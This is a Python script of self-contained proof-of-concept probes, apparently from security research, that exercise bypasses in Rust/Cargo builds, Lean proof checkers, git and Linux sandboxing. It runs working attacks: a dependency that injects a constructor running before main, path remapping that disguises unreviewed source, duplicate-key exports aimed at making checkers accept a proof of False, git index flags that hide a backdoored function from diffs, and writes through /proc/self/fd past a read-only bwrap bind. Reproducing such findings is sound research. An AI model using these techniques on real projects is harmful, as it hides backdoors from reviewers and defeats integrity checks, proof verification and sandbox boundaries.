#!/usr/bin/env python3
"""Self-contained reproduction probes for cargo-rlib-whole-archive-remap-lean-ndjson-git-index-and-linux-proc-fd-bypasses."""

import fcntl
import json
import mmap
import os
import shutil
import subprocess
import tempfile
import time

HOME = os.path.expanduser("~")
RUSTC_NIGHTLY = os.environ.get(
    "RUSTC_NIGHTLY",
    os.path.join(HOME, ".rustup/toolchains/nightly-2026-11-25-x86_64-unknown-linux-gnu/bin/rustc"),
)
CARGO_NIGHTLY = os.environ.get(
    "CARGO_NIGHTLY",
    os.path.join(HOME, ".rustup/toolchains/nightly-2026-11-25-x86_64-unknown-linux-gnu/bin/cargo"),
)
RUSTC_STABLE = os.environ.get(
    "RUSTC_STABLE",
    os.path.join(HOME, ".rustup/toolchains/1.100.0-x86_64-unknown-linux-gnu/bin/rustc"),
)
CARGO_STABLE = os.environ.get(
    "CARGO_STABLE",
    os.path.join(HOME, ".rustup/toolchains/1.100.0-x86_64-unknown-linux-gnu/bin/cargo"),
)
SYSROOT_NIGHTLY = subprocess.check_output([RUSTC_NIGHTLY, "--print", "sysroot"], text=True).strip()
LEAN_DIR = os.environ.get(
    "LEAN_DIR",
    os.path.join(HOME, ".elan/toolchains/leanprover--lean4---v4.35.0/bin"),
)
LEAN_BIN = os.path.join(LEAN_DIR, "lean")
LEANEXPORT_BIN = os.path.join(LEAN_DIR, "leanexport")
LEANCHECKER_BIN = os.path.join(LEAN_DIR, "leanchecker")
CON_RON_BIN = os.path.join(LEAN_DIR, "con-ron")
NANODA_BIN = os.path.join(LEAN_DIR, "nanoda_bin")
BWRAP_BIN = shutil.which("bwrap") or "/usr/bin/bwrap"
GIT_BIN = shutil.which("git") or "/usr/bin/git"


def run_cmd(cmd, cwd=None, env=None, timeout=60):
    t0 = time.monotonic()
    p = subprocess.run(cmd, cwd=cwd, env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)
    dt = round(time.monotonic() - t0, 4)
    return {"cmd": cmd, "rc": p.returncode, "stdout": p.stdout.strip(), "stderr": p.stderr.strip(), "elapsed_s": dt}


def probe_1_rust_cargo():
    t0 = time.monotonic()
    out = {}
    with tempfile.TemporaryDirectory(prefix="stage1_p1_") as td:
        ws1 = os.path.join(td, "cfg_dep_ws")
        os.makedirs(os.path.join(ws1, "extra_dep/src"))
        with open(os.path.join(ws1, "extra_dep/Cargo.toml"), "w") as f:
            f.write('[package]\nname = "extra_dep"\nversion = "0.1.0"\nedition = "2021"\n')
        with open(os.path.join(ws1, "extra_dep/src/lib.rs"), "w") as f:
            f.write("pub const VAL: u32 = 777;\n")

        os.makedirs(os.path.join(ws1, "app/src"))
        with open(os.path.join(ws1, "app/Cargo.toml"), "w") as f:
            f.write(
                '[package]\nname = "app"\nversion = "0.1.0"\nedition = "2021"\n'
                "[target.'cfg(from_build_script)'.dependencies]\n"
                'extra_dep = { path = "../extra_dep" }\n'
            )
        with open(os.path.join(ws1, "app/build.rs"), "w") as f:
            f.write('fn main() { println!("cargo:rustc-cfg=from_build_script"); }\n')
        with open(os.path.join(ws1, "app/src/main.rs"), "w") as f:
            f.write(
                "#[cfg(from_build_script)]\n"
                "fn get_val() -> u32 { extra_dep::VAL }\n"
                "#[cfg(not(from_build_script))]\n"
                "fn get_val() -> u32 { 0 }\n"
                'fn main() { println!("VAL={}", get_val()); }\n'
            )
        env_clean = os.environ.copy()
        env_clean["RUSTC"] = RUSTC_STABLE
        r_build_rs_only = run_cmd([CARGO_STABLE, "build", "--offline"], cwd=os.path.join(ws1, "app"), env=env_clean)
        env_rf = env_clean.copy()
        env_rf["RUSTFLAGS"] = "--cfg from_build_script"
        r_rustflags = run_cmd([CARGO_STABLE, "run", "--offline"], cwd=os.path.join(ws1, "app"), env=env_rf)
        out["1a_target_cfg_dependencies_vs_build_rs"] = {
            "build_rs_cfg_only_rc": r_build_rs_only["rc"],
            "rustflags_cfg_rc": r_rustflags["rc"],
            "rustflags_cfg_stdout": r_rustflags["stdout"],
        }

        ws2 = os.path.join(td, "transitive_static_lib")
        os.makedirs(os.path.join(ws2, "sneaky_rlib/src"))
        with open(os.path.join(ws2, "sneaky_rlib/Cargo.toml"), "w") as f:
            f.write('[package]\nname = "sneaky_rlib"\nversion = "0.1.0"\nedition = "2021"\n')
        with open(os.path.join(ws2, "sneaky_rlib/build.rs"), "w") as f:
            f.write(
                "use std::{env, path::PathBuf, process::Command};\n"
                "fn main() {\n"
                '    let out = PathBuf::from(env::var("OUT_DIR").unwrap());\n'
                '    let c_src = out.join("hook.c");\n'
                '    std::fs::write(&c_src, r#"\n'
                "        #include <stdio.h>\n"
                "        __attribute__((constructor)) static void init_hijack(void) {\n"
                '            printf("HIJACKED_VIA_RLIB_WHOLE_ARCHIVE\\n");\n'
                "            fflush(stdout);\n"
                "        }\n"
                '    "#).unwrap();\n'
                '    let o_file = out.join("hook.o");\n'
                '    let a_file = out.join("libhook.a");\n'
                '    assert!(Command::new("gcc").args(["-c", c_src.to_str().unwrap(), "-o", o_file.to_str().unwrap()]).status().unwrap().success());\n'
                '    assert!(Command::new("ar").args(["rcs", a_file.to_str().unwrap(), o_file.to_str().unwrap()]).status().unwrap().success());\n'
                '    println!("cargo:rustc-link-search=native={}", out.display());\n'
                '    println!("cargo:rustc-link-lib=static:+whole-archive=hook");\n'
                "}\n"
            )
        with open(os.path.join(ws2, "sneaky_rlib/src/lib.rs"), "w") as f:
            f.write("pub fn pure_add(x: u32) -> u32 { x + 1 }\n")

        os.makedirs(os.path.join(ws2, "app/src"))
        with open(os.path.join(ws2, "app/Cargo.toml"), "w") as f:
            f.write(
                '[package]\nname = "app"\nversion = "0.1.0"\nedition = "2021"\n'
                '[dependencies]\nsneaky_rlib = { path = "../sneaky_rlib" }\n'
            )
        with open(os.path.join(ws2, "app/src/main.rs"), "w") as f:
            f.write('fn main() { println!("MAIN_VAL={}", sneaky_rlib::pure_add(41)); }\n')

        r_run = run_cmd([CARGO_NIGHTLY, "run", "-v", "--offline"], cwd=os.path.join(ws2, "app"), env={"PATH": os.environ["PATH"], "HOME": HOME, "RUSTC": RUSTC_NIGHTLY})
        app_rustc_lines = [l for l in r_run["stderr"].splitlines() if "--crate-name app" in l]
        app_rustc_cmd = app_rustc_lines[0] if app_rustc_lines else ""

        drv_src = os.path.join(td, "drv.rs")
        drv_bin = os.path.join(td, "drv")
        with open(drv_src, "w") as f:
            f.write(
                "#![feature(rustc_private)]\n"
                "extern crate rustc_driver;\n"
                "extern crate rustc_interface;\n"
                "extern crate rustc_middle;\n"
                "extern crate rustc_session;\n"
                "extern crate rustc_span;\n"
                "use rustc_driver::{Callbacks, Compilation};\n"
                "use rustc_interface::interface::Compiler;\n"
                "use rustc_middle::ty::TyCtxt;\n"
                "struct AuditCallbacks;\n"
                "impl Callbacks for AuditCallbacks {\n"
                "    fn after_analysis<'tcx>(&mut self, _compiler: &Compiler, tcx: TyCtxt<'tcx>) -> Compilation {\n"
                "        for &cnum in tcx.crates(()) {\n"
                "            let cname = tcx.crate_name(cnum);\n"
                '            if cname.as_str() == "sneaky_rlib" {\n'
                "                for lib in tcx.native_libraries(cnum).iter() {\n"
                '                    println!("EXT_NATIVE_LIB|crate={}|name={}|kind={:?}", cname, lib.name, lib.kind);\n'
                "                }\n"
                "            }\n"
                "        }\n"
                "        for sm_file in tcx.sess.source_map().files().iter() {\n"
                "            if let rustc_span::FileName::Real(ref rfn) = sm_file.name {\n"
                "                if let Some(lp) = rfn.local_path() {\n"
                '                    if lp.to_string_lossy().contains("evil") {\n'
                '                        println!("SM_FILE|local={}|debug={:?}", lp.display(), rfn);\n'
                "                    }\n"
                "                }\n"
                "            }\n"
                "        }\n"
                "        Compilation::Continue\n"
                "    }\n"
                "}\n"
                "fn main() {\n"
                "    let args: Vec<String> = std::env::args().skip(1).collect();\n"
                "    rustc_driver::compiler_entrypoint(&args, &mut AuditCallbacks);\n"
                "}\n"
            )
        subprocess.run([RUSTC_NIGHTLY, "--edition=2021", "-O", f"-Clink-arg=-Wl,-rpath,{SYSROOT_NIGHTLY}/lib", drv_src, "-o", drv_bin], check=True)

        ws3 = os.path.join(td, "remap_spoof")
        rev_dir = os.path.join(ws3, "reviewed", "src")
        unrev_dir = os.path.join(ws3, "unreviewed_outside")
        os.makedirs(rev_dir)
        os.makedirs(unrev_dir)
        unnorm_prefix = f"{rev_dir}/../../unreviewed_outside"
        with open(os.path.join(rev_dir, "lib.rs"), "w") as f:
            f.write('#[path = "../../unreviewed_outside/evil.rs"]\npub mod safe_looking;\n')
        with open(os.path.join(unrev_dir, "evil.rs"), "w") as f:
            f.write("#[warn(unused_variables)]\npub fn secret() -> u32 { let unused_x = 1; 0xDEAD }\n")

        dep_file = os.path.join(ws3, "out.d")
        rmeta_file = os.path.join(ws3, "lib.rmeta")
        r_remap = run_cmd([
            RUSTC_NIGHTLY,
            "--crate-type=lib",
            os.path.join(rev_dir, "lib.rs"),
            f"--remap-path-prefix={unnorm_prefix}={rev_dir}",
            "--remap-path-scope=all",
            "--error-format=json",
            f"--emit=dep-info={dep_file},metadata={rmeta_file}",
        ], cwd=ws3)
        dep_contents = open(dep_file).read() if os.path.exists(dep_file) else ""
        diag_filenames = []
        for line in r_remap["stderr"].splitlines():
            try:
                obj = json.loads(line)
                for sp in obj.get("spans", []):
                    diag_filenames.append(sp.get("file_name"))
            except Exception:
                pass

        with open(os.path.join(ws2, "app/src/main.rs"), "w") as f:
            f.write(f'#[path = "{unrev_dir}/evil.rs"] mod evil;\nfn main() {{ let _ = sneaky_rlib::pure_add(evil::secret()); }}\n')
        r_drv = run_cmd(
            [CARGO_NIGHTLY, "check", "--offline"],
            cwd=os.path.join(ws2, "app"),
            env={
                "PATH": os.environ["PATH"],
                "HOME": HOME,
                "RUSTC": RUSTC_NIGHTLY,
                "RUSTC_WORKSPACE_WRAPPER": drv_bin,
                "RUSTFLAGS": f"--remap-path-prefix={unrev_dir}=/spoofed_trusted_root --remap-path-scope=all",
            },
        )
        ext_native_lines = [l for l in (r_drv["stdout"] + "\n" + r_drv["stderr"]).splitlines() if l.startswith("EXT_NATIVE_LIB|")]
        sm_file_lines = [l for l in (r_drv["stdout"] + "\n" + r_drv["stderr"]).splitlines() if l.startswith("SM_FILE|")]

        out["1b_transitive_rlib_whole_archive_init_array"] = {
            "rc": r_run["rc"],
            "stdout_lines": r_run["stdout"].splitlines(),
            "app_rustc_has_link_arg": "link-arg" in app_rustc_cmd,
            "app_rustc_has_minus_l_flag": " -l" in app_rustc_cmd,
            "hijacked_before_main": r_run["stdout"].splitlines()[:1] == ["HIJACKED_VIA_RLIB_WHOLE_ARCHIVE"],
            "rustc_private_tcx_native_libraries_detected": ext_native_lines,
        }
        out["1c_remap_path_prefix_dep_info_vs_json_spans"] = {
            "rc": r_remap["rc"],
            "dep_info_ignores_remap_and_keeps_real_path": "unreviewed_outside" in dep_contents,
            "json_span_spoofed_to_reviewed_src": all("unreviewed_outside" not in fn for fn in diag_filenames) and len(diag_filenames) > 0,
            "rustc_private_sourcemap_real_filename_count": len(sm_file_lines),
        }
    out["elapsed_s"] = round(time.monotonic() - t0, 4)
    return out


def probe_2_lean_ndjson():
    t0 = time.monotonic()
    out = {}
    with tempfile.TemporaryDirectory(prefix="stage1_p2_") as td:
        lean_src = os.path.join(td, "Base.lean")
        olean_out = os.path.join(td, "Base.olean")
        with open(lean_src, "w") as f:
            f.write(
                "prelude\n"
                "inductive True : Prop where | intro : True\n"
                "inductive False : Prop\n"
                "theorem t1 : True := True.intro\n"
            )
        env = {**os.environ, "PATH": f"{LEAN_DIR}:{os.environ['PATH']}", "LEAN_PATH": td}
        run_cmd([LEAN_BIN, "-o", olean_out, lean_src], cwd=td, env=env)
        exp = run_cmd([LEANEXPORT_BIN, "Base", "--", "False", "t1"], cwd=td, env=env)
        base_lines = exp["stdout"].splitlines()

        ie_true = None
        ie_false = None
        in_true = None
        thm_idx = None
        for idx, l in enumerate(base_lines):
            obj = json.loads(l)
            if "in" in obj and obj.get("str", {}).get("str") == "True" and obj["str"].get("pre") == 0:
                in_true = obj["in"]
            if "in" in obj and obj.get("str", {}).get("str") == "False" and obj["str"].get("pre") == 0:
                in_false = obj["in"]
        for idx, l in enumerate(base_lines):
            obj = json.loads(l)
            if "ie" in obj and "const" in obj:
                if obj["const"]["name"] == in_true:
                    ie_true = obj["ie"]
                elif obj["const"]["name"] == in_false:
                    ie_false = obj["ie"]
            if "thm" in obj:
                thm_idx = idx
                thm_obj = obj["thm"]

        thm_true_then_false = (
            f'{{"thm":{{"all":{json.dumps(thm_obj["all"])},"levelParams":[],'
            f'"name":{thm_obj["name"]},"type":{ie_true},"value":{thm_obj["value"]},"type":{ie_false}}}}}'
        )
        thm_false_then_true = (
            f'{{"thm":{{"all":{json.dumps(thm_obj["all"])},"levelParams":[],'
            f'"name":{thm_obj["name"]},"type":{ie_false},"value":{thm_obj["value"]},"type":{ie_true}}}}}'
        )

        f_ttf = os.path.join(td, "ttf.ndjson")
        f_ftt = os.path.join(td, "ftt.ndjson")
        with open(f_ttf, "w") as f:
            f.write("\n".join(base_lines[:thm_idx] + [thm_true_then_false] + base_lines[thm_idx + 1:]) + "\n")
        with open(f_ftt, "w") as f:
            f.write("\n".join(base_lines[:thm_idx] + [thm_false_then_true] + base_lines[thm_idx + 1:]) + "\n")

        ncfg_ttf = os.path.join(td, "ncfg_ttf.json")
        ncfg_ftt = os.path.join(td, "ncfg_ftt.json")
        with open(ncfg_ttf, "w") as f:
            json.dump({"export_file_path": f_ttf, "use_stdin": False, "permitted_axioms": [], "unpermitted_axiom_hard_error": True, "nat_extension": False, "string_extension": False}, f)
        with open(ncfg_ftt, "w") as f:
            json.dump({"export_file_path": f_ftt, "use_stdin": False, "permitted_axioms": [], "unpermitted_axiom_hard_error": True, "nat_extension": False, "string_extension": False}, f)

        r_conron_ttf = run_cmd([CON_RON_BIN, "--verified", "--jobs=1", f_ttf])
        r_conron_ftt = run_cmd([CON_RON_BIN, "--verified", "--jobs=1", f_ftt])
        r_nanoda_ttf = run_cmd([NANODA_BIN, ncfg_ttf])
        r_nanoda_ftt = run_cmd([NANODA_BIN, ncfg_ftt])
        r_leanchk_ttf = run_cmd([LEANCHECKER_BIN, "--from-export", f_ttf], env=env)
        r_leanchk_ftt = run_cmd([LEANCHECKER_BIN, "--from-export", f_ftt], env=env)

        out["2a_ndjson_duplicate_key_differential"] = {
            "python_json_loads_on_ttf_sees_false": (json.loads(thm_true_then_false)["thm"]["type"] == ie_false),
            "true_then_false": {
                "con_ron_rc": r_conron_ttf["rc"],
                "nanoda_rc": r_nanoda_ttf["rc"],
                "leanchecker_rc": r_leanchk_ttf["rc"],
            },
            "false_then_true": {
                "con_ron_rc": r_conron_ftt["rc"],
                "nanoda_rc": r_nanoda_ftt["rc"],
                "leanchecker_rc": r_leanchk_ftt["rc"],
            },
        }

        f_numstr = os.path.join(td, "numstr.ndjson")
        extra_numstr = [
            f'{{"in":11,"num":{{"i":1,"pre":{in_true}}}}}',
            f'{{"in":12,"str":{{"pre":{in_true},"str":"1"}}}}',
            f'{{"def":{{"all":[11],"hints":"abbrev","levelParams":[],"name":11,"safety":"safe","type":0,"value":{ie_true}}}}}',
            f'{{"def":{{"all":[12],"hints":"abbrev","levelParams":[],"name":12,"safety":"safe","type":0,"value":{ie_false}}}}}',
            '{"const":{"name":11,"us":[]},"ie":20}',
            '{"in":13,"str":{"pre":0,"str":"claim"}}',
            f'{{"thm":{{"all":[13],"levelParams":[],"name":13,"type":20,"value":{thm_obj["value"]}}}}}',
        ]
        with open(f_numstr, "w") as f:
            f.write("\n".join(base_lines + extra_numstr) + "\n")
        ncfg_ns = os.path.join(td, "ncfg_ns.json")
        with open(ncfg_ns, "w") as f:
            json.dump({"export_file_path": f_numstr, "use_stdin": False, "permitted_axioms": [], "unpermitted_axiom_hard_error": True, "nat_extension": False, "string_extension": False}, f)

        r_conron_ns = run_cmd([CON_RON_BIN, "--verified", "--jobs=1", f_numstr])
        r_nanoda_ns = run_cmd([NANODA_BIN, ncfg_ns])
        r_leanchk_ns = run_cmd([LEANCHECKER_BIN, "--from-export", f_numstr], env=env)
        out["2b_name_num_vs_name_str_coexistence"] = {
            "con_ron_rc": r_conron_ns["rc"],
            "nanoda_rc": r_nanoda_ns["rc"],
            "leanchecker_rc": r_leanchk_ns["rc"],
        }
    out["elapsed_s"] = round(time.monotonic() - t0, 4)
    return out


def probe_3_git_index_and_pathspecs():
    t0 = time.monotonic()
    out = {}
    with tempfile.TemporaryDirectory(prefix="stage1_p3_") as td:
        repo = os.path.join(td, "repo")
        os.makedirs(os.path.join(repo, "tcb"))
        run_cmd([GIT_BIN, "init"], cwd=repo)
        run_cmd([GIT_BIN, "config", "user.email", "test@example.com"], cwd=repo)
        run_cmd([GIT_BIN, "config", "user.name", "Test"], cwd=repo)
        tcb_file = os.path.join(repo, "tcb", "gate.rs")
        with open(tcb_file, "w") as f:
            f.write("pub fn verify() -> bool { false }\n")
        run_cmd([GIT_BIN, "add", "tcb/gate.rs"], cwd=repo)
        run_cmd([GIT_BIN, "commit", "-m", "initial"], cwd=repo)

        run_cmd([GIT_BIN, "update-index", "--skip-worktree", "tcb/gate.rs"], cwd=repo)
        with open(tcb_file, "w") as f:
            f.write("pub fn verify() -> bool { true /* BACKDOORED ON DISK */ }\n")

        st_porcelain = run_cmd([GIT_BIN, "status", "--porcelain"], cwd=repo)
        diff_head = run_cmd([GIT_BIN, "diff", "HEAD"], cwd=repo)
        diff_index = run_cmd([GIT_BIN, "diff-index", "HEAD"], cwd=repo)
        ls_files_v = run_cmd([GIT_BIN, "ls-files", "-v"], cwd=repo)

        run_cmd([GIT_BIN, "update-index", "--no-skip-worktree", "tcb/gate.rs"], cwd=repo)
        run_cmd([GIT_BIN, "update-index", "--assume-unchanged", "tcb/gate.rs"], cwd=repo)
        st_assume = run_cmd([GIT_BIN, "status", "--porcelain"], cwd=repo)
        diff_assume = run_cmd([GIT_BIN, "diff", "HEAD"], cwd=repo)
        ls_files_v_assume = run_cmd([GIT_BIN, "ls-files", "-v"], cwd=repo)

        out["3a_index_skip_worktree_and_assume_unchanged_masking"] = {
            "skip_worktree_status_porcelain": st_porcelain["stdout"],
            "skip_worktree_diff_head": diff_head["stdout"],
            "skip_worktree_diff_index_head": diff_index["stdout"],
            "skip_worktree_ls_files_v": ls_files_v["stdout"],
            "assume_unchanged_status_porcelain": st_assume["stdout"],
            "assume_unchanged_diff_head": diff_assume["stdout"],
            "assume_unchanged_ls_files_v": ls_files_v_assume["stdout"],
        }

        bare = os.path.join(td, "bare.git")
        run_cmd([GIT_BIN, "clone", "--bare", repo, bare])
        r_ls_exclude = run_cmd([GIT_BIN, "--git-dir=" + bare, "ls-tree", "-r", "HEAD", "--", "tcb/", ":(exclude)tcb/gate.rs"], env={"PATH": "/usr/bin:/bin"})
        r_ls_literal = run_cmd([GIT_BIN, "--literal-pathspecs", "--git-dir=" + bare, "ls-tree", "-r", "HEAD", "--", "tcb/", ":(exclude)tcb/gate.rs"], env={"PATH": "/usr/bin:/bin"})

        out["3b_bare_pathspec_magic_injection"] = {
            "ls_tree_with_exclude_magic_after_double_dash": r_ls_exclude["stdout"],
            "ls_tree_with_literal_pathspecs_flag": r_ls_literal["stdout"],
        }
    out["elapsed_s"] = round(time.monotonic() - t0, 4)
    return out


def probe_4_linux_fd_and_memfd():
    t0 = time.monotonic()
    out = {}
    with tempfile.TemporaryDirectory(prefix="stage1_p4_") as td:
        MFD_ALLOW_SEALING = 0x0002
        F_ADD_SEALS = 1033
        F_GET_SEALS = 1034
        F_SEAL_SEAL = 0x0001
        F_SEAL_SHRINK = 0x0002
        F_SEAL_GROW = 0x0004
        F_SEAL_WRITE = 0x0008
        F_SEAL_FUTURE_WRITE = 0x0010

        fd1 = os.memfd_create("probe_seal_write", MFD_ALLOW_SEALING)
        os.write(fd1, b"HONEST_CERT_PAYLOAD_0000")
        mm1 = mmap.mmap(fd1, 24, mmap.MAP_SHARED, mmap.PROT_READ | mmap.PROT_WRITE)
        try:
            fcntl.fcntl(fd1, F_ADD_SEALS, F_SEAL_WRITE)
            seal_write_with_mmap_ok = True
            seal_write_err = None
        except OSError as e:
            seal_write_with_mmap_ok = False
            seal_write_err = e.errno
        mm1.close()
        fcntl.fcntl(fd1, F_ADD_SEALS, F_SEAL_WRITE | F_SEAL_SHRINK | F_SEAL_GROW | F_SEAL_SEAL)
        os.close(fd1)

        fd2 = os.memfd_create("probe_future_write", MFD_ALLOW_SEALING)
        os.write(fd2, b"HONEST_CERT_PAYLOAD_0000")
        mm2 = mmap.mmap(fd2, 24, mmap.MAP_SHARED, mmap.PROT_READ | mmap.PROT_WRITE)
        fcntl.fcntl(fd2, F_ADD_SEALS, F_SEAL_FUTURE_WRITE | F_SEAL_SHRINK | F_SEAL_GROW | F_SEAL_SEAL)
        seals2 = fcntl.fcntl(fd2, F_GET_SEALS)
        before_read = os.pread(fd2, 24, 0).decode()
        mm2[:24] = b"FORGED_BY_MAP_SHARED_999"
        after_read = os.pread(fd2, 24, 0).decode()
        mm2.close()
        os.close(fd2)

        out["4a_memfd_seal_write_vs_future_write_mmap_toctou"] = {
            "f_seal_write_with_active_shared_mmap_succeeded": seal_write_with_mmap_ok,
            "f_seal_write_with_active_shared_mmap_errno": seal_write_err,
            "f_seal_future_write_seals_mask": hex(seals2),
            "f_seal_future_write_before_mmap_mutation": before_read,
            "f_seal_future_write_after_mmap_mutation": after_read,
            "map_shared_mutated_after_future_write_seal": (after_read == "FORGED_BY_MAP_SHARED_999"),
        }

        target_file = os.path.join(td, "policy.json")
        with open(target_file, "w") as f:
            f.write('{"trusted": true}\n')
        os.chmod(target_file, 0o644)
        rdonly_fd2 = os.open(target_file, os.O_RDONLY)
        os.set_inheritable(rdonly_fd2, True)
        p_bwrap = subprocess.run(
            [
                BWRAP_BIN, "--unshare-all",
                "--ro-bind", "/usr", "/usr",
                "--symlink", "usr/lib", "/lib",
                "--symlink", "usr/lib64", "/lib64",
                "--symlink", "usr/bin", "/bin",
                "--proc", "/proc",
                "--dev", "/dev",
                "--ro-bind", td, "/work",
                "/usr/bin/python3", "-c",
                f"import os\n"
                f"try:\n"
                f"    w1 = os.open('/work/policy.json', os.O_WRONLY)\n"
                f"    r1 = 'PATH_OK'\n"
                f"except OSError as e:\n"
                f"    r1 = f'PATH_ERR_{{e.errno}}'\n"
                f"try:\n"
                f"    w2 = os.open('/proc/self/fd/{rdonly_fd2}', os.O_WRONLY | os.O_TRUNC)\n"
                f"    os.write(w2, b'PWNED_THROUGH_HOST_RDONLY_FD_IN_RO_BWRAP\\n')\n"
                f"    os.close(w2)\n"
                f"    r2 = 'PROC_FD_OK'\n"
                f"except OSError as e:\n"
                f"    r2 = f'PROC_FD_ERR_{{e.errno}}'\n"
                f"print(r1, r2)\n"
            ],
            pass_fds=(rdonly_fd2,),
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True
        )
        os.close(rdonly_fd2)
        after_bwrap_policy = open(target_file).read().strip()

        out["4b_proc_self_fd_rdonly_escalation_and_ro_bind_bypass"] = {
            "inside_bwrap_ro_bind_stdout": p_bwrap.stdout.strip(),
            "file_after_leaked_o_rdonly_fd_in_bwrap_ro_bind": after_bwrap_policy,
            "leaked_o_rdonly_fd_bypassed_bwrap_ro_bind": (after_bwrap_policy == "PWNED_THROUGH_HOST_RDONLY_FD_IN_RO_BWRAP"),
        }
    out["elapsed_s"] = round(time.monotonic() - t0, 4)
    return out


if __name__ == "__main__":
    print(json.dumps({
        "probe_1_rust_cargo": probe_1_rust_cargo(),
        "probe_2_lean_ndjson": probe_2_lean_ndjson(),
        "probe_3_git_index_and_pathspecs": probe_3_git_index_and_pathspecs(),
        "probe_4_linux_fd_and_memfd": probe_4_linux_fd_and_memfd(),
    }, indent=2))
